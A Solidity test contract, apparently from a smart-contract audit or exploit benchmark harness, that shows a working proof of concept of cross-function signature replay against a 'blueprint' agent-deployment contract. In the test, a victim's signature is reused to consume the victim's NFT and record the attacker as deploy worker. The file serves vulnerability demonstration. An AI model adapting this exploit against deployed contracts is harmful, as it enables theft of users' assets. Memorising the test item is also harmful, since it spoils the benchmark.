// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L05_r2 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    MockERC721 internal nft;
    bytes32 internal pid;
    string internal base64Proposal;
    string internal serverURL;
    uint256 internal tokenId;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _setupVictim();

        // Victim signs a deployment request intended for createAgentWithTokenWithSig.
        // The digest covers only (projectId, base64Proposal, serverURL) — not the
        // function selector, tokenId, tokenAddress or privateWorkerAddress.
        (bytes memory sig, ) = generateSignature(pid, base64Proposal, serverURL);

        // Attacker replays that signature into the NFT path, choosing an arbitrary
        // tokenId (victim's NFT) and themselves as the private worker.
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid,
            base64Proposal,
            attacker,
            serverURL,
            sig,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("crossFunctionSigReuse", address(blueprint), data);
        assertTrue(ok, "cross-function signature reuse failed");

        // Harmful effects: victim's agent was created on victim's behalf, the
        // victim's NFT tokenId is now permanently consumed, and the attacker is
        // recorded as the deploy worker for the victim's request.
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(reqId != bytes32(0), "victim agent not created");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "victim NFT not consumed");
        (uint8 status, address worker) = _deploymentStatus(reqId);
        assertEq(uint256(status), 2, "request not in Pickup");
        assertEq(worker, attacker, "attacker not recorded as worker");
    }

    function _deploymentStatus(bytes32 reqId) private view returns (uint8, address) {
        (uint8 s, address w) = _readDeploymentStatus(reqId);
        return (s, w);
    }

    function _readDeploymentStatus(bytes32 reqId) private view returns (uint8, address) {
        // requestDeploymentStatus is a public mapping returning (Status, address)
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqId)
        );
        require(ok, "status read failed");
        return abi.decode(ret, (uint8, address));
    }

    function _setupProtocol() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        pid = keccak256(abi.encodePacked("L05-cross-function-reuse"));
        base64Proposal = "base64Proposal";
        serverURL = "https://app.crestal.network";
        tokenId = 42;
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        nft.mint(victim, tokenId);
    }
}

